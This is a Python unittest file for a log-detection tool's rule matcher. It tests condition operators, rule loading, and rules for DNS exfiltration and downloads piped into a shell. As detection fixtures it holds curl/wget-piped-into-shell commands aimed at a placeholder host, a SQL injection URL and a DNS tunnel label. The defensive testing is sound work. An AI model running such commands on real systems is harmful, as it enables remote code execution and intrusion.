"""Rule model and matcher tests."""
import json
import os
import tempfile
import unittest

from loghawk.rules import Rule, load_rule, load_rules, matches

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))




class AllValuesTests(unittest.TestCase):
    """A list-valued condition on one field: every value has to hold."""

    def test_a_three_value_rule_fails_when_only_two_are_present(self):
        from loghawk.rules import matches, matches_compiled, compile_spec

        spec = {"command_line:contains_all": ["a", "b", "c"]}
        self.assertFalse(matches({"command_line": "a b"}, spec),
                         "two of three values matched a rule that requires all three")
        self.assertFalse(matches({"command_line": "a c"}, spec))
        self.assertTrue(matches({"command_line": "a b c"}, spec))
        self.assertTrue(matches({"command_line": "xa yb zc"}, spec))
        node = compile_spec(spec)
        for flat in ({"command_line": "a b"}, {"command_line": "a b c"},
                     {"command_line": "xa yb zc"}, {"command_line": ""}):
            self.assertEqual(matches(flat, spec), matches_compiled(flat, node))

    def test_a_single_value_list_is_the_plain_operator(self):
        from loghawk.rules import matches

        for value in ("a", "xa", "", "A"):
            flat = {"command_line": value}
            self.assertEqual(matches(flat, {"command_line:contains": "a"}),
                             matches(flat, {"command_line:contains_all": ["a"]}),
                             "a one-value _all is not the same as the plain operator")

    def test_every_operator_has_an_all_form(self):
        from loghawk.rules import matches

        self.assertTrue(matches({"process_name": "C:\\Windows\\a.exe"},
                                {"process_name:startswith_all": ["c:\\windows", "c:"]}))
        self.assertFalse(matches({"process_name": "C:\\Windows\\a.exe"},
                                 {"process_name:startswith_all": ["c:\\windows", "b:"]}))
        self.assertTrue(matches({"process_name": "/bin/bash"},
                                {"process_name:endswith_all": ["/bash", "ash"]}))
        self.assertTrue(matches({"user": "root"},
                                {"user:regex_all": ["^ro", "ot$"]}))
        self.assertFalse(matches({"user": "root"}, {"user:regex_all": ["^ro", "xx$"]}))

    def test_an_empty_list_never_matches(self):
        from loghawk.rules import matches

        self.assertFalse(matches({"command_line": "anything"},
                                 {"command_line:contains_all": []}))


class AllOfTests(unittest.TestCase):
    """A conjunction of OR-groups: "A and B" where each of A and B is alternatives."""

    SPEC = {
        "all_of": [
            {"any_of": [{"user": "root"}, {"user": "admin"}]},
            {"process_name:contains": "bash"},
        ]
    }

    def test_both_groups_have_to_hold(self):
        from loghawk.rules import matches, matches_compiled, compile_spec

        self.assertTrue(matches({"user": "root", "process_name": "/bin/bash"}, self.SPEC))
        self.assertTrue(matches({"user": "admin", "process_name": "/usr/bin/bash"}, self.SPEC))
        self.assertFalse(matches({"user": "nobody", "process_name": "/bin/bash"}, self.SPEC))
        self.assertFalse(matches({"user": "root", "process_name": "/bin/sh"}, self.SPEC))
        # the compiled path the engine takes agrees with the reference on every case
        node = compile_spec(self.SPEC)
        for flat in ({"user": "root", "process_name": "/bin/bash"},
                     {"user": "admin", "process_name": "/usr/bin/bash"},
                     {"user": "nobody", "process_name": "/bin/bash"},
                     {"user": "root", "process_name": "/bin/sh"}):
            self.assertEqual(matches(flat, self.SPEC), matches_compiled(flat, node))

    def test_all_of_combines_with_none_of(self):
        from loghawk.rules import matches

        spec = dict(self.SPEC)
        spec["none_of"] = [{"process_name:contains": "restricted"}]
        self.assertTrue(matches({"user": "root", "process_name": "/bin/bash"}, spec))
        self.assertFalse(matches({"user": "root", "process_name": "/bin/bash restricted"}, spec))


class MatcherTests(unittest.TestCase):
    def setUp(self):
        self.flat = {
            "event_type": "http_request",
            "url_decoded": "http://x/a?id=1 UNION SELECT password FROM users",
            "status_code": 200,
            "user_agent": "sqlmap/1.7",
        }

    def test_regex_operator(self):
        self.assertTrue(matches(self.flat, {"url_decoded:regex": "union\\s+select"}))

    def test_contains_is_case_insensitive(self):
        self.assertTrue(matches(self.flat, {"user_agent:contains": "SQLMAP"}))

    def test_in_operator_with_ints(self):
        self.assertTrue(matches({"event_id": 4625}, {"event_id:in": [4624, 4625]}))
        self.assertFalse(matches({"event_id": 4624}, {"event_id:in": [4625]}))

    def test_gte(self):
        self.assertTrue(matches(self.flat, {"status_code:gte": 200}))
        self.assertFalse(matches(self.flat, {"status_code:gte": 400}))

    def test_any_of_and_none_of(self):
        spec = {"any_of": [{"user_agent:contains": "nikto"}, {"user_agent:contains": "sqlmap"}]}
        self.assertTrue(matches(self.flat, spec))
        self.assertTrue(matches(self.flat, {"none_of": [{"user_agent:contains": "nikto"}]}))
        self.assertFalse(matches(self.flat, {"none_of": [{"user_agent:contains": "sqlmap"}]}))

    def test_missing_field_does_not_match(self):
        self.assertFalse(matches({}, {"user:eq": "root"}))


class RuleLoadingTests(unittest.TestCase):
    def test_repository_rules_are_valid(self):
        rules = load_rules([os.path.join(ROOT, "rules")])
        self.assertGreaterEqual(len(rules), 35)
        for rule in rules:
            self.assertTrue(rule.mitre, "%s has no ATT&CK mapping" % rule.id)
            self.assertIn(rule.severity, ("critical", "high", "medium", "low", "info"))
            self.assertTrue(0.0 <= rule.confidence <= 1.0)
            self.assertTrue(rule.description, "%s has no description" % rule.id)
            self.assertTrue(rule.response, "%s has no response steps" % rule.id)
            for entry in rule.mitre:
                self.assertRegex(entry["id"], r"^T\d{4}(\.\d{3})?$")

    def test_a_bare_path_is_one_path_not_a_string_of_characters(self):
        # load_rules("rules") iterated the characters of the string, matched no
        # directory and no ".json", and returned an empty list in silence: a triage
        # run with it was twelve times faster than the real thing because it ran no
        # rules at all, and nothing said so.
        single = load_rules(os.path.join(ROOT, "rules"))
        listed = load_rules([os.path.join(ROOT, "rules")])
        self.assertGreaterEqual(len(single), 35)
        self.assertEqual([r.id for r in single], [r.id for r in listed])

    def test_a_path_that_is_not_a_rule_set_is_empty_rather_than_a_crash(self):
        with tempfile.TemporaryDirectory() as directory:
            self.assertEqual([], load_rules(directory))

    def test_duplicate_ids_are_rejected(self):
        payload = {
            "id": "LH-TEST-001",
            "title": "test",
            "source": ["sshd"],
            "match": {"event_type": "auth_failure"},
            "mitre": [{"id": "T1110", "tactic": "Credential Access", "name": "Brute Force"}],
            "severity": "low",
            "confidence": 0.5,
        }
        with tempfile.TemporaryDirectory() as directory:
            for name in ("a.json", "b.json"):
                with open(os.path.join(directory, name), "w", encoding="utf-8") as handle:
                    json.dump(payload, handle)
            with self.assertRaises(ValueError):
                load_rules([directory])

    def test_invalid_severity_is_rejected(self):
        with self.assertRaises(ValueError):
            load_rule({"id": "X", "title": "y", "severity": "spicy"})

    def test_threshold_rule_defaults(self):
        rule = load_rule({"id": "X", "title": "y", "threshold": 5, "group_by": "src_ip"})
        self.assertEqual(rule.threshold, 5)
        self.assertEqual(rule.group_by, ["src_ip"])


if __name__ == "__main__":
    unittest.main()


class ExfiltrationOverDnsTests(unittest.TestCase):
    """LH-WIN-037: a DNS label longer than a hostname label should be.

    The threshold is 40 characters because the goodware corpus measured for it
    (682 evtx files, 1,026,289 events, 1,780 DNS queries) tops out at 32. The
    boundary is tested in both directions so the number in the rule cannot drift
    away from the number in the test.
    """

    def _rule(self):
        for rule in load_rules([os.path.join(ROOT, "rules")]):
            if rule.id == "LH-WIN-037":
                return rule
        self.fail("LH-WIN-037 is not in the rule tree")

    def _fires(self, name):
        return matches({"event_type": "dns_query", "QueryName": name}, self._rule().match)

    def test_forty_characters_does_not_fire_and_forty_one_does(self):
        self.assertFalse(self._fires("a" * 40 + ".example.com"),
                         "a 40-character label fired a rule whose threshold is 41")
        self.assertTrue(self._fires("a" * 41 + ".example.com"),
                        "a 41-character label did not fire the rule written for it")

    def test_the_longest_label_in_the_goodware_corpus_does_not_fire(self):
        # 32 characters, the longest label measured across 1,780 real queries.
        self.assertFalse(self._fires("7856354515399aec3c60bd731711bdea.safeframe.googlesyndication.com"))

    def test_a_tunnel_payload_label_fires(self):
        # The T1048.003 capture's payload: 121 characters in one label.
        self.assertTrue(self._fires("dsafdasfsadfdasdfasdfasdfasdfasfdasadfasfaasdfasdfasdasfdasdfsadfsafasffasdasdfasddafasfdasfasddafasdfasfasdafdasasdfdasd.google.com"))

    def test_a_long_parent_does_not_make_a_short_label_fire(self):
        # A name longer than 40 characters built from short labels is a name, not
        # a payload: the rule reads the label, not the whole name.
        self.assertFalse(self._fires("one.two.three.four.five.six.seven.eight.nine.example.com"))


class DownloadPipedIntoAnInterpreterTests(unittest.TestCase):
    """LH-LNX-003 reads a bare shell pipe, not the escaped pipes in a grep list.

    The T1082 enumeration capture carries `grep -w "aria2c\\|arp\\|...\\|curl\\|...\\|sh\\|..."`,
    which satisfied the old regex because a `\\|` separator looks exactly like a
    pipe to a pattern that cannot tell them apart. That false match was the only
    line in the corpus the rule had ever matched, which is why it sat on the
    no-real-sample list: a rule whose one candidate sample is a false positive has
    never fired on anything.
    """

    def _rule(self):
        for rule in load_rules([os.path.join(ROOT, "rules")]):
            if rule.id == "LH-LNX-003":
                return rule
        self.fail("LH-LNX-003 is not in the rule tree")

    def test_a_grep_word_list_does_not_fire(self):
        command = ('grep -w aria2c\\|arp\\|ash\\|awk\\|base64\\|bash\\|busybox\\|cat\\|curl\\|'
                   'cut\\|dash\\|sh\\|wget /tmp/list')
        self.assertFalse(matches({"command": command}, self._rule().match),
                         "a grep word list fired the download-piped-into-a-shell rule")

    def test_a_real_pipe_still_fires(self):
        for command in ("curl -s http://host/x.sh | sh",
                        "wget -qO- http://host/x | bash",
                        "base64 -d payload.b64 | sh"):
            self.assertTrue(matches({"command": command}, self._rule().match),
                            "a real download piped into an interpreter stopped firing: %s" % command)
